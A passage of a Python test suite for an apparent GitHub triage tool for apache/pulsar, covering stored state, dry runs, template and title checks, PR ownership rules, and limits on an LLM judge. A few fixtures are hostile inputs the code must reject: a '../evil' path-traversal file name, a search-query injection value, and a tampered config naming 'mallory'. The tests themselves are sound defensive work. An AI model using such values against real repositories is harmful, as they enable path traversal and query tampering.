        path = Path(tempfile.mkdtemp()) / "state.json"
        figures = {"created_at": None, "followers": 0, "public_repos": 1, "public_contributions": 0, "repos_with_commits": 0}
        st = State(str(path), CFG, "dry-run")
        st.start()
        st.remember_people({"profile|spread": {**figures, "repos_with_prs": 90}, "profile|quiet": {**figures, "repos_with_prs": 0},
                            "hist|quiet": {"merged_prs": 1, "open_prs": 1, "issues_authored": 0}})
        st.save()

        def after(days):
            data = json.loads(path.read_text())
            for e in data["people"].values():
                e["at"] = (datetime.now(timezone.utc) - timedelta(days=days)).strftime("%Y-%m-%dT%H:%M:%SZ")
            path.write_text(json.dumps(data))
            return sorted(State(str(path), CFG, "dry-run").known_people())
        self.assertEqual(after(0.5), ["hist|quiet", "profile|quiet", "profile|spread"])
        self.assertEqual(after(-1), [])  # a date in the future is not believed
        # After a day only the account that is over the repository-spread line is still known; after 30 days, none.
        self.assertEqual(after(2), ["profile|spread"])
        self.assertEqual(after(31), [])

    def test_summary_with_rows_from_the_state(self):
        import triage
        row = {"kind": "pr", "number": 5, "url": "https://github.com/apache/pulsar/pull/5", "author": "alice", "lane": "needs-author",
               "lane_why": ["open triage requests"], "priority": "low", "state": "maintainer", "flags": ["duplicate"], "value": [],
               "score": 0, "skip": None, "title": "t", "requests": ["title", "template"],
               "proposals": [{"action": "close", "reason": "#4 was opened earlier for issue #100"}]}
        text = triage._summary([], False, [row], None)
        # Counted, not listed: the table does not grow with every run. What waits for a maintainer stays.
        self.assertIn("1 unchanged since the last run", text)
        self.assertNotIn("| Item |", text)
        self.assertNotIn("pull/5) | `alice`", text)
        self.assertIn("**close**: #4 was opened earlier", text)

    def test_run_with_state(self):
        """The run loop itself, with GitHub replaced: what is skipped, read again, recorded and stored."""
        import argparse, contextlib, io, json, tempfile
        from pathlib import Path
        import triage
        from triage_lib import collect
        tmp = Path(tempfile.mkdtemp())
        items = {1: pr(number=1, updated_at="2026-12-10T10:00:00Z", created_at=ago(30)),
                 2: pr(number=2, updated_at="2026-12-10T10:00:00Z", created_at=ago(30), incomplete=["linked issue #9"]),
                 3: pr(number=3, updated_at="2026-12-10T10:00:00Z", created_at=ago(30), linked_issues=[issue_ref()])}
        reads, changed = [], [set()]

        def run(**kw):
            args = argparse.Namespace(apply=False, no_llm=True, model=None, permission_mode=None, limit=10, verbose=False,
                                      state=str(tmp / "state.json"), reset_state=False, summary=str(tmp / "summary.md"), json=None,
                                      pr=None, issue=None, prs=True, issues=False, order="updated-desc")
            vars(args).update(kw)
            reads.clear()
            (tmp / "summary.md").write_text("")
            with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                triage.cmd_run(args, CFG)
            return sorted(reads), (tmp / "summary.md").read_text()
        saved = (triage._targets, collect.collect, collect.issues_changed_since, triage._is_committer, dict(collect._cache))
        triage._targets = lambda args, cfg: [{"kind": "pr", "number": n, "reason": "new", "author": "alice",
                                              "association": "NONE", "updated_at": items[n]["updated_at"]} for n in items]
        collect.collect = lambda repo, kind, n, cfg, author=None: (reads.append(n), dict(items[n]))[1]
        collect.issues_changed_since = lambda repo, since: changed[0]
        triage._is_committer = lambda repo, t: False
        try:
            self.assertEqual(run()[0], [1, 2, 3])
            # The second run reads only the item that could not be read completely: that one is never remembered.
            again, summary = run()
            self.assertEqual(again, [2])
            self.assertIn("2 unchanged since the last run", summary)
            # An issue that a row rests on changed: that row is dropped before anything else.
            changed[0] = {100}
            self.assertEqual(run()[0], [2, 3])
            changed[0] = set()
            # The item moved, the state was reset, or the run has other settings: read again.
            items[1] = {**items[1], "updated_at": "2026-12-10T11:00:00Z"}
            self.assertEqual(run()[0], [1, 2])
            self.assertEqual(run(model="other")[0], [1, 2, 3])
            self.assertEqual(run(model="other")[0], [2])
            self.assertEqual(run(model="other", reset_state=True)[0], [1, 2, 3])
            # The reporter's own PR brings the other PR for the issue into the run, once, even with a stored row.
            items[1] = {**items[1], "updated_at": "2026-12-10T12:00:00Z", "author": author(login="bob"), "linked_issues": [
                issue_ref(open_prs=[{"number": 3, "author": "alice", "created_at": ago(9), "is_draft": False}])]}
            read, summary = run(model="other")
            self.assertEqual(read, [1, 2, 3])
            self.assertEqual(summary.count("[pr #3]"), 1)
            self.assertNotIn("unchanged", summary)
            # The stored file holds no verdict text and builds no link from its own content.
            data = json.loads((tmp / "state.json").read_text())
            self.assertEqual(sorted(data["items"]), ["pr/1", "pr/3"])
        finally:
            triage._targets, collect.collect, collect.issues_changed_since, triage._is_committer = saved[:4]
            collect._cache.clear()
            collect._cache.update(saved[4])

    def test_dry_run_without_push_access(self):
        """A contributor's token cannot read anybody's permission: a dry run makes a provisional plan, --apply skips."""
        import argparse, contextlib, io, tempfile
        import triage
        from triage_lib import github
        tmp = Path(tempfile.mkdtemp())
        writes = []

        def rest(method, path, body=None, **kw):
            if "/collaborators/" in path:
                raise github.GitHubError(403, '{"message":"Must have push access to view collaborator permission."}')
            if method != "GET":
                writes.append((method, path))
                return {}
            if path.endswith("/contents/.asf.yaml"):
                return "github:\n  description: Pulsar\n"
            return {"state": "open", "head": {"sha": pr()["head_sha"]}, "draft": False, "updated_at": pr()["updated_at"]}

        def graphql(query, variables=None, **kw):
            return {"m": {"issueCount": 3}, "o": {"issueCount": 1}, "i": {"issueCount": 0}}

        def read(repo, kind, n, cfg, author_login=None):
            # What collect_pr does with the author: the lookups go to the faked GitHub.
            a = collect.author_info(repo, {"author": {"login": "alice", "__typename": "User"}, "authorAssociation": "CONTRIBUTOR"})
            return pr(number=n, author={**a, "profile": author()["profile"]}, incomplete=list(a["unread"]))

        def call(command, **kw):
            args = argparse.Namespace(apply=False, no_llm=True, model=None, permission_mode=None, limit=10, verbose=False,
                                      state=str(tmp / "state.json"), reset_state=False, summary=str(tmp / "summary.md"), json=None,
                                      pr=[1], issue=None, prs=False, issues=False, order="updated-desc", patches=False, verdict=None)
            vars(args).update(kw)
            (tmp / "summary.md").write_text("")
            out = io.StringIO()
            with contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
                command(args, CFG)
            return out.getvalue(), (tmp / "summary.md").read_text()
        saved = (github.rest, github.graphql, collect.collect, dict(collect._cache))
        github.rest, github.graphql, collect.collect = rest, graphql, read
        collect._cache.clear()
        try:
            # The 403 is the only gap.
            self.assertEqual(read("apache/pulsar", "pr", 1, CFG)["incomplete"], ["the author's permission on the repository"])
            # A dry run makes a plan: the author is taken for a contributor, and the output says so.
            out, summary = call(triage.cmd_run)
            self.assertNotIn("skipped", out)
            self.assertIn("state: passed", out)
            self.assertIn("note: provisional: the author's permission on the repository could not be read with this token", out)
            self.assertIn("### Provisional plans", summary)
            self.assertIn("- #1: provisional: the author's permission", summary)
            self.assertNotIn("Not triaged: incomplete data", summary)
            # A provisional plan is not remembered: the next run reads the item again.
            self.assertEqual(json.loads((tmp / "state.json").read_text())["items"], {})
            # The interactive flow: collect and decide without --apply.
            collected = json.loads(call(triage.cmd_collect)[0])
            self.assertIsNone(collected["skip"])
            self.assertIs(collected["item"]["author"]["is_committer"], False)
            self.assertIn("could not be read with this token", collected["item"]["provisional"])
            self.assertIn("state: passed", call(triage.cmd_decide)[0])
            # With --apply nothing changes: the item is skipped and nothing is written.
            out, summary = call(triage.cmd_run, apply=True)
            self.assertIn("skipped: could not be read completely: the author's permission on the repository", out)
            self.assertIn("Not triaged: incomplete data", summary)
            self.assertIn("skipped: could not be read completely", call(triage.cmd_decide, apply=True)[0])
            self.assertEqual(writes, [])
            # Any other gap still skips the item in a dry run too.
            collect.collect = lambda repo, kind, n, cfg, author_login=None: {**read(repo, kind, n, cfg), "incomplete": [
                "the author's permission on the repository", "linked issue #100"]}
            self.assertIn("skipped: could not be read completely", call(triage.cmd_run)[0])
        finally:
            github.rest, github.graphql, collect.collect = saved[:3]
            collect._cache.clear()
            collect._cache.update(saved[3])

    def test_title_rules_from_the_workflow_file(self):
        workflow = """
jobs:
  main:
    steps:
      - uses: someone/some-action@0123
        with:
          # feat -> feature
          types: |
            fix
            chore
          # ml -> managed ledger
          scopes: |
            broker
            kernel
            bad scope here
          headerPattern: '^\\[(\\w*?)\\](?:\\[(.*?)\\])?(?:\\s*)(.*)$'
          headerPatternCorrespondence: type, scope, subject
"""
        rules = S.parse_title_rules(workflow)
        self.assertEqual((rules["types"], rules["scopes"]), (["fix", "chore"], ["broker", "kernel"]))
        self.assertIsNone(S.title_problem("[chore][kernel] Tidy up", rules))
        self.assertIn("`fix`, `chore`", S.title_problem("[improve][broker] Do it", rules))
        self.assertIn("`broker`, `kernel`", S.title_problem("[fix][client] Do it", rules))
        # Nothing usable in the file: the built-in copy is used. A pattern that is not one is ignored.
        self.assertIsNone(S.parse_title_rules("name: x\non: push\n"))
        self.assertIsNone(S.parse_title_rules(None))
        broken = S.parse_title_rules(workflow.replace("(.*)$'", "(.*$'"))
        self.assertEqual(broken["pattern"], S.TITLE_RULES["pattern"])
        p = self.plan(pr(title="[chore][kernel] Tidy up", title_rules=rules), None)
        self.assertNotIn("title", [r["code"] for r in p["requests"]])
        self.assertIn("title", [r["code"] for r in self.plan(pr(title="[chore][kernel] Tidy up"), None)["requests"]])

    def test_description_is_read_when_the_form_is_not_followed(self):
        codes = lambda p: [r["code"] for r in p["requests"]]  # noqa: E731
        prose = ("Lookups fail with a 500 when the bundle is being unloaded, because the ownership cache is read before "
                 "the unload finishes. This moves the check after the wait and returns a redirect instead. "
                 "Added OwnershipCacheTest.testLookupDuringUnload, which fails without the change. " * 2)
        item = pr(body=prose)
        sig = decide.compute_signals(item, CFG)
        self.assertEqual(sig["template"]["essentials_missing"], ["motivation", "modifications", "verification"])
        self.assertIn("description", decide.questions(item, sig))
        # Without the judge the form check stands, and names the three parts.
        p = self.plan(item, None)
        self.assertIn("template", codes(p))
        self.assertIn("how the change was tested", p["comment"])
        # The judge found all of it: nothing is asked for. It found a part: only the rest is asked for.
        p = self.plan(item, {"description_covers": ["motivation", "modifications", "verification"]})
        self.assertNotIn("template", codes(p))
        self.assertTrue(any("in its own way" in n for n in p["notes"]))
        p = self.plan(item, {"description_covers": ["motivation", "modifications"]})
        self.assertEqual([r["missing"] for r in p["requests"] if r["code"] == "template"], [["verification"]])
        self.assertNotIn("why the change is needed (", p["comment"])
        # The judge cannot add a request: sections that are there stay accepted whatever it says.
        self.assertNotIn("template", codes(self.plan(pr(), {"description_covers": []})))
        # Not asked where there is nothing to read, or where the answer would change nothing.
        for other in (pr(body="fix"), pr(body=prose, reviews=[comment("dave", "", state="APPROVED", is_committer=True)]), pr()):
            self.assertNotIn("description", decide.questions(other, decide.compute_signals(other, CFG)))
        # The testing part is one of the three: the template's untouched alternatives are not an answer.
        self.assertEqual(S.pr_template_check(GOOD_BODY)["essentials_missing"], [])
        untouched = GOOD_BODY.split("### Verifying this change")[0] + (
            "### Verifying this change\n\n- [ ] Make sure that the change passes the CI checks.\n\n"
            "This change is a trivial rework / code cleanup without any test coverage.\n\n*(or)*\n\n"
            "This change is already covered by existing tests, such as *(please describe tests)*.\n\n*(or)*\n\n"
            "This change added tests and can be verified as follows:\n")
        self.assertEqual(S.pr_template_check(untouched)["essentials_missing"], ["verification"])
        self.assertIn("still lists all the alternatives", self.plan(pr(body=untouched), None)["comment"])
        only_box = GOOD_BODY.split("### Verifying this change")[0] + (
            "### Verifying this change\n\n- [ ] Make sure that the change passes the CI checks.\n")
        self.assertEqual(S.pr_template_check(only_box)["essentials_missing"], ["verification"])
        # A proposal or a documentation change has no tests to describe.
        doc = pr(body=only_box, files=[{"path": "pip/pip-999.md", "status": "added", "additions": 90, "deletions": 0, "patch": "+x"}])
        self.assertEqual(decide.compute_signals(doc, CFG)["template"]["essentials_missing"], [])
        self.assertEqual(decide.validate_verdict("pr", {"description_covers": ["nonsense"]})[1],
                         ["description_covers must be a list of ['motivation', 'modifications', 'verification']"])

    def test_repository_files_kept_between_runs(self):
        from triage_lib import collect, github
        saved = (dict(collect._cache), dict(collect._stored_files), github.graphql, github.rest)
        calls = []
        current = "github:\n  protected_branches:\n    master:\n      bypass_users:\n        - alice\n"
        github.graphql = lambda q, v=None, **kw: (calls.append("oid"), {"repository": {
            "f0": {"oid": collect._blob_hash(current)}, "f1": None}})[1]
        github.rest = lambda *a, **kw: (calls.append("read"), current)[1]
        try:
            # The stored copy is what the branch has: used, for the price of one small request.
            collect._cache.clear()
            collect.import_files({".asf.yaml": current, "x.yml": "gone", "../evil": "x", ".big": "x" * 200_000})
            self.assertEqual((collect.bypass_users("apache/pulsar"), calls), ({"alice"}, ["oid"]))
            self.assertEqual(collect.export_files("apache/pulsar"), {".asf.yaml": current})
            # A copy that differs (stale, or put there by somebody) is not used: the file is read.
            collect._cache.clear()
            calls.clear()
            collect.import_files({".asf.yaml": current.replace("alice", "mallory")})
            self.assertEqual((collect.bypass_users("apache/pulsar"), calls), ({"alice"}, ["oid", "read"]))
            self.assertEqual(collect._blob_hash("hello\n"), "ce013625030ba8dba906f756967f9e9ca394464a")
        finally:
            collect._cache.clear()
            collect._cache.update(saved[0])
            collect._stored_files.clear()
            collect._stored_files.update(saved[1])
            github.graphql, github.rest = saved[2:]

    def test_oversight_checkbox_time_from_template_history(self):
        from triage_lib import collect, github
        saved = (dict(collect._cache), dict(collect._stored_files), dict(collect._stored_facts), github.graphql, github.rest)
        box = "### Human oversight\n\n- [ ] I have reviewed and verified this change myself, I will answer.\n"
        versions = {"c3": "### Motivation\n" + box + "more\n", "c2": "### Motivation\n" + box, "c1": "### Motivation\n"}
        calls = []

        def rest(method, path, **kw):
            calls.append(path.split("apache/pulsar/")[-1])
            if "/commits?" in path:
                return [{"sha": s, "commit": {"committer": {"date": f"2026-11-1{n}T08:00:00Z"}}} for n, s in ((3, "c3"), (2, "c2"), (1, "c1"))]
            return versions[path.split("ref=")[1]] if "ref=" in path else versions["c3"]
        github.rest, github.graphql = rest, lambda *a, **kw: {"repository": {}}
        try:
            # The line came in with c2: its commit time, plus the grace period. Found once per run.
            collect._cache.clear()
            collect.import_files({})
            collect.import_facts({})
            self.assertEqual(collect.oversight_since("apache/pulsar", CFG), "2026-11-13T08:00:00Z")
            self.assertEqual(len(calls), 4)  # the template, its commits, c2 and c1
            self.assertEqual(collect.oversight_since("apache/pulsar", CFG), "2026-11-13T08:00:00Z")
            self.assertEqual(len(calls), 4)
            # The next run knows it from the state while the template is the same: only the template is read.
            facts = collect.export_facts()
            self.assertEqual(facts["oversight_box"]["since"], "2026-11-12T08:00:00Z")
            collect._cache.clear()
            calls.clear()
            collect.import_facts(json.loads(json.dumps(facts)))
            self.assertEqual((collect.oversight_since("apache/pulsar", CFG), len(calls)), ("2026-11-13T08:00:00Z", 1))
            # The template changed in another place: the time is kept, the history is not read again.
            collect._cache.clear()
            calls.clear()
            collect.import_facts({"oversight_box": {"blob": "0" * 40, "since": "2026-11-12T08:00:00Z"}})
            self.assertEqual((collect.oversight_since("apache/pulsar", CFG), len(calls)), ("2026-11-13T08:00:00Z", 1))
            self.assertEqual(collect.export_facts()["oversight_box"]["blob"], facts["oversight_box"]["blob"])
            # An entry that does not look like ours is not used.
            for bad in ({"oversight_box": {"blob": "zz", "since": "2020-01-01T00:00:00Z"}},
                        {"oversight_box": {"blob": facts["oversight_box"]["blob"], "since": "2999-01-01T00:00:00Z"}},
                        {"oversight_box": {"blob": facts["oversight_box"]["blob"], "since": "yesterday"}}, "x"):
                collect._cache.clear()
                collect.import_facts(bad)
                self.assertEqual(collect.oversight_since("apache/pulsar", CFG), "2026-11-13T08:00:00Z")
            # A template without the line: not asked for. The same when the history cannot be read.
            collect._cache.clear()
            collect.import_facts({})
            versions["c3"] = "### Motivation\n"
            self.assertEqual(collect.oversight_since("apache/pulsar", CFG), "")
            collect._cache.clear()
            collect.import_facts({})
            versions["c3"] = box

            def failing(method, path, **kw):
                if "/commits?" in path:
                    raise github.GitHubError(502, "bad gateway")
                return rest(method, path, **kw)
            github.rest = failing
            self.assertEqual(collect.oversight_since("apache/pulsar", CFG), "")
        finally:
            collect._cache.clear()
            collect._cache.update(saved[0])
            collect._stored_files.clear()
            collect._stored_files.update(saved[1])
            collect._stored_facts.clear()
            collect._stored_facts.update(saved[2])
            github.graphql, github.rest = saved[3:]
        # The plan uses the time found for the item, and a time in the configuration wins over it.
        box_missing = decide.decide(pr(oversight_since=ago(1)), CFG)
        self.assertEqual([r["code"] for r in box_missing["requests"]], [])
        self.assertEqual([r["code"] for r in decide.decide(pr(oversight_since=ago(30)), CFG)["requests"]], ["oversight-box"])
        cfg = {**copy.deepcopy(CFG), "oversight_checkbox_since": "2020-01-01"}
        self.assertEqual([r["code"] for r in decide.decide(pr(oversight_since=""), cfg)["requests"]], ["oversight-box"])
        self.assertEqual(decide.decide(pr(oversight_since="not a time"), CFG)["requests"], [])

    def test_issues_from_before_the_triage_are_not_picked_up(self):
        from triage_lib import collect, github
        import triage
        saved = (dict(collect._cache), dict(collect._stored_facts), github.graphql, github.rest)
        queries, rest_calls, commits = [], [], [[{"commit": {"committer": {"date": "2026-11-20T09:00:00Z"}}},
                                                 {"commit": {"committer": {"date": "2026-11-15T10:00:00Z"}}}]]

        def graphql(q, v=None, **kw):
            queries.append(v["q"])
            return {"search": {"nodes": [], "pageInfo": {"endCursor": None, "hasNextPage": False}, "issueCount": 399}}

        def rest(method, path, **kw):
            rest_calls.append(path)
            if commits[0] is None:
                raise github.GitHubError(502, "bad gateway")
            return commits[0]
        github.graphql, github.rest = graphql, rest

        def new_query(kind, cfg=CFG):
            queries.clear()
            collect.candidates("apache/pulsar", kind, cfg)
            return next((q for q in queries if "-label:" in q), None)
        try:
            collect._cache.clear()
            collect.import_facts({})
            # New issues: only those opened since the workflow file came to the default branch (its oldest commit).
            self.assertIn(" created:>=2026-11-15T10:00:00Z", new_query("issue"))
            self.assertIn(".github/workflows/triage.yaml", rest_calls[0])
            # Pull requests are picked up whatever their age, and so are issues a committer asked for with the label.
            self.assertNotIn("created:", new_query("pr"))
            self.assertFalse(any("created:" in q for q in queries if "triage/retriage" in q))
            # Looked up once and kept between runs.
            facts = collect.export_facts()
            self.assertEqual(facts["in_use"], {"since": "2026-11-15T10:00:00Z"})
            collect._cache.clear()
            rest_calls.clear()
            collect.import_facts(json.loads(json.dumps(facts)))
            self.assertIn(" created:>=2026-11-15T10:00:00Z", new_query("issue"))
            self.assertEqual(rest_calls, [])
            # The summary says how many are left out and where to see them.
            older = collect.older_issues("apache/pulsar", CFG)
            self.assertEqual((older["since"], older["count"]), ("2026-11-15T10:00:00Z", 399))
            self.assertIn("created:<2026-11-15T10:00:00Z", queries[-1])
            text = triage._summary([], True, None, None, older)
            self.assertIn("399 open issue(s)", text)
            self.assertIn("https://github.com/apache/pulsar/issues?q=is%3Aissue", text)
            # A time in the configuration wins. An entry in the state that is not ours is not used.
            cfg = {**copy.deepcopy(CFG), "issues_since": "2026-01-01T00:00:00Z"}
            self.assertIn(" created:>=2026-01-01T00:00:00Z", new_query("issue", cfg))
            for bad in ({"in_use": {"since": "2999-01-01T00:00:00Z"}}, {"in_use": {"since": "x created:>=1"}}, {"in_use": "x"}):
                collect.import_facts(bad)
                self.assertNotIn("in_use", collect.export_facts())
            # No such workflow in the repository (a run by hand elsewhere): no limit, and nothing to say.
            collect._cache.clear()
            collect.import_facts({})
            commits[0] = []
            self.assertNotIn("created:", new_query("issue"))
            self.assertIsNone(collect.older_issues("apache/pulsar", CFG))
            # The time could not be found out: no new issues in this run, the other searches still run.
            collect._cache.clear()
            commits[0] = None
            self.assertIsNone(new_query("issue"))
            self.assertEqual(len(queries), 3)
            self.assertIn("could not be found out", triage._summary([], True, None, None, collect.older_issues("apache/pulsar", CFG)))
            self.assertNotIn("in_use", collect.export_facts())
        finally:
            collect._cache.clear()
            collect._cache.update(saved[0])
            collect._stored_facts.clear()
            collect._stored_facts.update(saved[1])
            github.graphql, github.rest = saved[2:]

    def test_apply_is_gated(self):
        from triage_lib import actions, github
        item = pr(linked_issues=[issue_ref(willing_to_submit_pr=True, updated_at="2026-12-10T00:00:00Z")])
        calls, issue_changed = [], [False]

        def rest(method, path, body=None, **kw):
            calls.append((method, path.split("apache/pulsar/")[-1]))
            if method == "GET" and path.endswith("/issues/100"):
                return {"updated_at": "2026-12-11T00:00:00Z" if issue_changed[0] else "2026-12-10T00:00:00Z"}
            if method == "GET":
                return {"state": "open", "head": {"sha": item["head_sha"]}, "draft": False, "updated_at": item.get("updated_at")}
            return {}
        orig, github.rest = github.rest, rest
        try:
            def run(**enforce):
                calls.clear()
                cfg = load_config({"enforce": enforce})
                plan = decide.decide(item, cfg, None)
                plan["updated_at"] = item.get("updated_at")
                actions.apply("apache/pulsar", plan, cfg)
                return [c for c in calls if c[0] != "GET"]
            # Comment and labels by default; the close only when it is enforced.
            self.assertNotIn(("PATCH", "issues/1"), run())
            self.assertIn(("POST", "issues/1/comments"), run())
            self.assertIn(("PATCH", "issues/1"), run(close=True))
            # Nothing at all when commenting and labelling are off.
            self.assertEqual(run(comment=False, label=False), [])
            # The issue changed after the plan was made: nothing is written.
            issue_changed[0] = True
            self.assertEqual(run(close=True), [])
        finally:
            github.rest = orig

    def test_waiting_without_news_is_not_judged_every_hour(self):
        asked = [comment("dave", "Are you a bot? Please follow the community rules.", is_committer=True, created_at=ago(4)),
                 comment("alice", "The assertion is fixed now.", created_at=ago(2))]
        item = pr(comments=asked, labels=[L["waiting"], L["accountability"]])
        p = self.plan(item, {})
        self.assertEqual((p["state"], p["comment"], p["refresh_waiting"]), ("waiting", None, True))

    def test_ownership_as_the_community_rule_says(self):
        # Someone asks on the issue and opens a PR two hours later, without an answer (apache/pulsar#27905).
        asked = [comment("alice", "I can take this one. Are you planning to open a PR yourself?", created_at=ago(0.2))]
        taken = pr(linked_issues=[issue_ref(willing_to_submit_pr=True, comments=asked)])
        p = self.plan(taken, None)
        self.assertEqual((p["state"], p["flags"], p["close"], p["lane"]), ("maintainer", ["duplicate"], False, "needs-maintainer"))
        self.assertEqual(p["proposals"][0]["action"], "close")
        p = self.plan(taken, None, close=True)
        self.assertEqual((p["state"], p["close"]), ("waiting", True))
        self.assertNotIn("Human oversight", p["comment"])  # a closing comment gives only the reason for closing
        engaged = [issue_ref(open_prs=[{"number": 7, "author": "bob", "created_at": ago(0.1), "is_draft": False}],
                             comments=[comment("bob", "@alice I had a fix in progress and opened #7.")])]
        self.assertTrue(self.plan(pr(linked_issues=engaged), None, close=True)["close"])  # the reporter's PR is the answer
        for words in ("You are not the reporter of that issue", "I'm willing to submit a PR!", "@bob: if you would rather hand this issue over, untick",
                      "Closing this pull request"):
            self.assertIn(words, p["comment"])
        # A committer's approval of the PR changes nothing: the reviewer may not have noticed.
        approval = [comment("dave", "", state="APPROVED", is_committer=True)]
        self.assertTrue(self.plan(pr(linked_issues=taken["linked_issues"], reviews=approval), None, close=True)["close"])
        # Not for committers, and not for the issue's assignee (the reporter may have forgotten to untick).
        self.assertEqual(self.plan(pr(author=author(is_committer=True), linked_issues=taken["linked_issues"]), None, close=True)["proposals"], [])
        assigned = [issue_ref(willing_to_submit_pr=True, assignees=["alice"])]
        self.assertEqual(self.plan(pr(linked_issues=assigned), None, close=True)["state"], "passed")
        # ... and not for a login in bypass_users of .asf.yaml, also when the reporter has a PR or another PR came first.
        listed = author(bypass_user=True)
        for issue in (taken["linked_issues"][0], issue_ref(open_prs=[{"number": 7, "author": "bob", "created_at": ago(9), "is_draft": False}]),
                      issue_ref(open_prs=[{"number": 7, "author": "carol", "created_at": ago(9), "is_draft": False}])):
            item = pr(author=listed, linked_issues=[issue])
            p = self.plan(item, None, close=True)
            self.assertEqual((p["state"], p["close"], p["flags"], p["requests"]), ("passed", False, [], []))
            self.assertNotIn("ownership", decide.questions(item, decide.compute_signals(item, CFG)))
        # The reporter's own PR takes precedence whether it came first or later, and whether or not the box is ticked.
        for when in (ago(9), ago(0.1)):
            theirs = [issue_ref(open_prs=[{"number": 7, "author": "bob", "created_at": when, "is_draft": False}])]
            p = self.plan(pr(linked_issues=theirs, author=author(merged_prs=9)), None, close=True)
            self.assertEqual((p["close"], [r["code"] for r in p["requests"]]), (True, ["duplicate-author-has-pr"]))
            self.assertIn("whichever PR was opened first", p["comment"])
        # A second PR for an issue that somebody else already has a PR for: a duplicate, closed for an author
        # without a track record. A known contributor's PR is left to the reviewers.
        dup = [issue_ref(open_prs=[{"number": 7, "author": "carol", "created_at": ago(9), "is_draft": False}])]
        p = self.plan(pr(linked_issues=dup), None, close=True)
        self.assertEqual((p["close"], [r["code"] for r in p["requests"]][-1]), (True, "duplicate-earlier-pr"))
        self.assertEqual(self.plan(pr(linked_issues=dup, author=author(merged_prs=9)), None, close=True)["requests"], [])
    def test_own_earlier_pr_is_not_competing(self):
        mine = {"number": 3, "author": "alice", "created_at": ago(9), "is_draft": False}
        theirs = {"number": 4, "author": "carol", "created_at": ago(8), "is_draft": False}
        self.assertEqual(self.plan(pr(linked_issues=[issue_ref(open_prs=[mine])]))["requests"], [])
        self.assertEqual(self.plan(pr(linked_issues=[issue_ref(open_prs=[mine, theirs])]))["requests"][0]["other_pr"], 4)

    def test_issue_author_has_pr(self):
        item = pr(number=2, linked_issues=[issue_ref(willing_to_submit_pr=True, open_prs=[
            {"number": 1, "author": "bob", "created_at": ago(3), "is_draft": False}])])
        p = self.plan(item, JUDGED)
        self.assertEqual(p["requests"][0]["code"], "duplicate-author-has-pr")
        self.assertIn("#1", p["comment"])

    def test_accountability_and_retriage(self):
        spread = author(profile={**author()["profile"], "repos_with_prs": 69})
        p = self.plan(pr(author=spread))
        self.assertEqual(p["state"], "waiting")
        self.assertIn("accountability", p["flags"])
        self.assertIn("A human is in the loop and is accountable", p["comment"])
        self.assertIn("69 public repositories", p["comment"])
        prev = {"requests": ["accountability"], "round": 1}
        # Not repeated when nothing changed.
        again = self.plan(pr(author=spread, previous=prev, labels=[L["waiting"], L["accountability"]]))
        self.assertEqual((again["state"], again["comment"], again["labels_add"]), ("waiting", None, [L["priority_low"]]))
        # ... and the waiting label is renewed, so the item comes back only after the author's next response.
        self.assertTrue(again["refresh_waiting"])
        self.assertFalse(p["refresh_waiting"])
        # The author answered in their own words: passes, flags removed.
        said = [comment("alice", "I wrote this fix myself and ran BrokerServiceTest locally before pushing.")]
        answered = pr(author=spread, previous=prev, labels=[L["waiting"], L["accountability"]], comments=said)
        ok = self.plan(answered, {"confirmed_oversight": True, "oversight_quote": "ran BrokerServiceTest locally before pushing"})
        self.assertEqual(ok["state"], "passed")
        # ... but not on the judge's word alone: the quote must be in a comment by the author.
        for quote in ("", "I reviewed everything carefully"):
            no = self.plan(answered, {"confirmed_oversight": True, "oversight_quote": quote})
            self.assertEqual(no["state"], "waiting")
        self.assertEqual(set(ok["labels_remove"]), {L["waiting"], L["accountability"]})
        self.assertEqual(ok["score"], self.plan(pr())["score"])  # an answered reminder costs no ranking points
        # A committer asks for another round: said again, and the retriage label goes.
        re = self.plan(pr(author=spread, previous=prev, labels=[L["waiting"], L["accountability"], L["retriage"]]))
        self.assertIn("A committer asked", re["comment"])
        self.assertIn(L["retriage"], re["labels_remove"])
        # The label put on by someone who is not a committer is taken off without another round.
        no = self.plan(pr(author=spread, previous=prev, retriage_requested=False, labels=[L["waiting"], L["accountability"], L["retriage"]]))
        self.assertEqual((no["comment"], L["retriage"] in no["labels_remove"]), (None, True))

    def test_model_alone_cannot_block(self):
        body = GOOD_BODY + "\n@/tmp/pr-body.txt is the description\n"
        harsh = {"low_effort": "strong", "low_effort_quote": "@/tmp/pr-body.txt is the description"}
        # A claim needs its quote in the author's text: without one it has no effect at all.
        self.assertEqual(self.plan(pr(), harsh)["state"], "passed")
        self.assertIn("no matching quote", self.plan(pr(), harsh)["notes"][0])
        # With the quote it can ask for the confirmation of oversight, and nothing more than that.
        p = self.plan(pr(body=body), harsh, close=True, request_changes=True)
        self.assertEqual((p["close"], p["review"], p["state"]), (False, None, "waiting"))
        self.assertEqual([r["code"] for r in p["requests"]], ["accountability"])
        # On an author with a track record it is a note for the maintainer only.
        trusted = self.plan(pr(body=body, author=author(merged_prs=9)), harsh)
        self.assertEqual((trusted["state"], trusted["flags"]), ("passed", []))

    def test_questions_gate_the_judge(self):
        q = decide.questions
        sig = lambda item: decide.compute_signals(item, CFG)  # noqa: E731
        # A contributor with a track record and nothing contested: the judge is not called at all.
        known = pr(author=author(merged_prs=9))
        self.assertEqual(q(known, sig(known)), [])
        # No track record: is there a person behind the text?
        self.assertEqual(q(pr(), sig(pr())), ["effort"])
        # Wording that may describe a deployment: asked about usage.
        user = pr(author=author(merged_prs=9), body=GOOD_BODY + "We hit this in production on our clusters running 4.0.3.")
        self.assertEqual(q(user, sig(user)), ["usage"])
        # Someone else's issue with an owner; an earlier accountability request.
        owned = pr(author=author(merged_prs=9), previous={"requests": ["accountability"], "round": 1},
                   linked_issues=[issue_ref(willing_to_submit_pr=True, comments=[comment("bob", "@alice go ahead")])])
        self.assertEqual(q(owned, sig(owned)), ["ownership", "oversight"])
        # Committers and drafts: never.
        for item in (pr(author=author(is_committer=True)), pr(is_draft=True)):
            self.assertEqual(q(item, sig(item)), [])
    def test_invalid_verdict_falls_back(self):
        v, errors = decide.validate_verdict("pr", {"low_effort": "extreme", "confirmed_oversight": "yes", "bogus": 1,
                                                   "real_user": "strong", "real_user_quote": 7})
        self.assertEqual(len(errors), 3)
        self.assertEqual((v["low_effort"], v["confirmed_oversight"], v["real_user"], v["real_user_quote"]), ("none", False, "strong", ""))
    def test_security_is_silent(self):
        p = self.plan(pr(title="[fix][broker] Fix an authentication bypass", body="no template"), {"low_effort": "strong", "low_effort_quote": "no template"})
        self.assertEqual((p["state"], p["comment"], p["requests"], p["flags"]), ("maintainer", None, [], []))
